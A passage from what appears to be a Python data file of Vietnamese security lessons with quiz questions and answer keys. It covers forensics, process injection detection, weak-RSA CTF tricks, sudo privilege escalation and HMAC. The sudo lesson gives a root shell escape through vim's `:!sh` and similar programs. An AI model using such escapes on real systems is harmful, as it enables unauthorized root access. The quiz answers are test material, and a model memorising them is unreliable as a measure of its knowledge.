     "Bằng chứng số chỉ có giá trị khi bạn chứng minh được nó chưa bị sửa. Vì vậy đừng cắm thẳng ổ cứng nghi vấn vào máy mình: chỉ cần cắm vào, Windows đã có thể tự ghi thêm lên ổ. "
     "Người ta gắn ổ qua một thiết bị gọi là write blocker, nó cho đọc nhưng chặn mọi lệnh ghi.\n\n"
     "Tiếp theo là tạo bản sao từng bit rồi tính hash, thường là SHA-256, cho cả bản gốc lẫn bản sao. Hai giá trị khớp nhau thì bản sao đúng nguyên vẹn. Mọi phân tích "
     "về sau đều làm trên bản sao.\n\n"
     "Cuối cùng là ghi lại chuỗi hành trình bằng chứng: ai cầm, lúc nào, để làm gì, giao cho ai. Thiếu một mắt xích là có cớ để người ta bác bỏ nó.",
     [("Thiết bị nào cho đọc ổ cứng nhưng chặn mọi lệnh ghi?", ["write blocker", "writeblocker"],
       "Write blocker có loại phần cứng và phần mềm. Loại phần cứng thường được tin cậy hơn vì không phụ thuộc hệ điều hành."),
      ("Hàm hash nào thường dùng để chứng minh bản sao còn nguyên vẹn?", ["SHA-256", "SHA256"],
       "MD5 và SHA-1 đã bị tạo được va chạm nên không nên dùng một mình. SHA-256 là lựa chọn phổ biến hiện nay.")]),

    ("malware", "Mã độc trốn trong tiến trình tử tế",
     "Chạy một file lạ thì dễ bị chú ý, nên mã độc thích chui vào một tiến trình có sẵn như `explorer.exe`. Cách cổ điển: xin một vùng nhớ trong tiến trình kia, "
     "chép mã vào, rồi tạo một luồng để chạy đoạn mã đó. Sysmon ghi việc tạo luồng trong tiến trình khác ở Event ID 8.\n\n"
     "Một biến thể khác là process hollowing. Mã độc khởi động một chương trình hợp lệ ở trạng thái tạm dừng, khoét bỏ ruột bên trong, thay bằng mã của nó rồi cho chạy tiếp. "
     "Nhìn trong Task Manager vẫn là cái tên quen thuộc.\n\n"
     "Vì tên không đáng tin, hãy nhìn hành vi: `svchost.exe` không phải con của `services.exe`, hay `notepad.exe` tự dưng nối ra một máy chủ lạ, đều đáng mở ra xem.",
     [("Sysmon ghi việc tạo luồng trong tiến trình khác ở Event ID nào?", ["8"],
       "Event ID 8 là CreateRemoteThread. Vài phần mềm hợp lệ cũng làm vậy, nên cần nhìn cặp nguồn và đích."),
      ("Kỹ thuật khoét ruột một tiến trình hợp lệ rồi thay mã gọi là gì?", ["process hollowing", "hollowing"],
       "Hollowing để lại dấu: nội dung trong bộ nhớ không khớp với file trên ổ đĩa. Sysmon có Event ID 25 để bắt kiểu can thiệp này.")]),

    ("ctf", "RSA trong CTF: tìm chỗ người ta làm ẩu",
     "RSA dựa trên việc nhân hai số nguyên tố lớn thì dễ, còn tách ngược lại thì rất khó. Khoá công khai gồm n, tích của hai số đó, và e. Hầu như ở đâu bạn cũng thấy "
     "e bằng 65537.\n\n"
     "Đề CTF không bắt bạn phá RSA thật, mà giấu một chỗ làm ẩu. Nếu n nhỏ, tra thử trên trang factordb xem đã có ai tách chưa. Nếu e bằng 3 và thông điệp ngắn, không được đệm, "
     "lấy căn bậc ba của bản mã có khi ra luôn. Nếu có hai khoá khác nhau, thử tính gcd, tức ước chung lớn nhất, của hai số n: máy sinh số ngẫu nhiên kém có thể dùng lại "
     "một số nguyên tố, và khi đó cả hai khoá cùng vỡ.\n\n"
     "Chuyện dùng lại số nguyên tố này từng xảy ra ngoài đời: năm 2012 các nhà nghiên cứu quét Internet và tính ra khoá riêng của hàng chục nghìn máy theo đúng cách đó.",
     [("Giá trị e phổ biến nhất trong khoá RSA là bao nhiêu?", ["65537"],
       "65537 là số nguyên tố và chỉ có hai bit 1, nên tính nhanh mà tránh được các lỗi hay gặp khi e bằng 3."),
      ("Có hai số n nghi dùng chung một số nguyên tố, tính gì để tìm ra nó?", ["gcd", "ước chung lớn nhất", "UCLN"],
       "gcd của hai n chính là số nguyên tố dùng chung. Tính gcd rất nhanh, kể cả với số vài nghìn bit.")]),

    ("linux", "sudo -l: câu đầu tiên nên hỏi",
     "Có được một tài khoản thường trên máy Linux, việc đầu tiên nên thử là gõ `sudo -l`. Lệnh này liệt kê những gì tài khoản đó được phép chạy với quyền của người khác, thường là root. "
     "Dòng nào có chữ NOPASSWD nghĩa là chạy được mà không hỏi mật khẩu.\n\n"
     "Nghe vô hại, nhưng nhiều chương trình có cách mở ra một shell từ bên trong. Được phép chạy `vim` bằng sudo tức là có root, vì trong vim gõ `:!sh` là ra shell. "
     "`less`, `find`, `awk` hay `tar` cũng vậy. Trang GTFOBins liệt kê sẵn cách làm cho từng chương trình.\n\n"
     "Nếu bạn là người quản trị: chỉ cấp đúng lệnh cần dùng, ghi đường dẫn đầy đủ, tránh dấu * trong luật, và đừng cấp quyền cho chương trình nào có thể mở shell.",
     [("Lệnh nào liệt kê những gì bạn được chạy bằng sudo?", ["sudo -l", "sudo --list"],
       "sudo -l có mặt trong mọi danh sách kiểm tra leo quyền trên Linux, vì nhanh và hay trúng."),
      ("Từ khoá nào trong luật sudo cho chạy mà không hỏi mật khẩu?", ["NOPASSWD"],
       "NOPASSWD tiện cho việc tự động hoá, nhưng ai chiếm được tài khoản đó thì có luôn quyền kèm theo.")]),

    ("crypto", "Hash thôi chưa đủ, phải có khoá",
     "Gửi kèm hash để người nhận biết dữ liệu không bị sửa, nghe hợp lý, nhưng kẻ đứng giữa sửa dữ liệu rồi tính lại hash là xong. Muốn chặn thì hash phải trộn với một khoá bí mật "
     "mà chỉ hai bên biết. Cách làm chuẩn tên là HMAC.\n\n"
     "Đừng tự chế bằng cách nối khoá vào trước dữ liệu rồi lấy SHA-256. Với những hàm như SHA-256, biết hash và độ dài đầu vào là tính tiếp được hash của dữ liệu nối thêm phía sau, "
     "không cần biết khoá. Kiểu tấn công đó gọi là length extension.\n\n"
     "HMAC tránh được vì nó hash hai lần, lần sau bọc lấy lần trước. Bạn gặp HMAC mỗi ngày: chữ ký HS256 trong JWT, chữ ký webhook của GitHub, và mã sáu số trong "
     "ứng dụng xác thực đều dùng nó.",
     [("Cách chuẩn để trộn khoá bí mật vào hash tên là gì?", ["HMAC"],
       "HMAC cho người nhận biết hai điều cùng lúc: dữ liệu chưa bị sửa, và người gửi có khoá."),
      ("Kiểu tấn công nối thêm dữ liệu mà không cần biết khoá gọi là gì?", ["length extension", "length extension attack"],
       "SHA-256 và MD5 dính lỗi này khi dùng kiểu nối khoá vào trước. SHA-3 và HMAC thì không.")]),
]
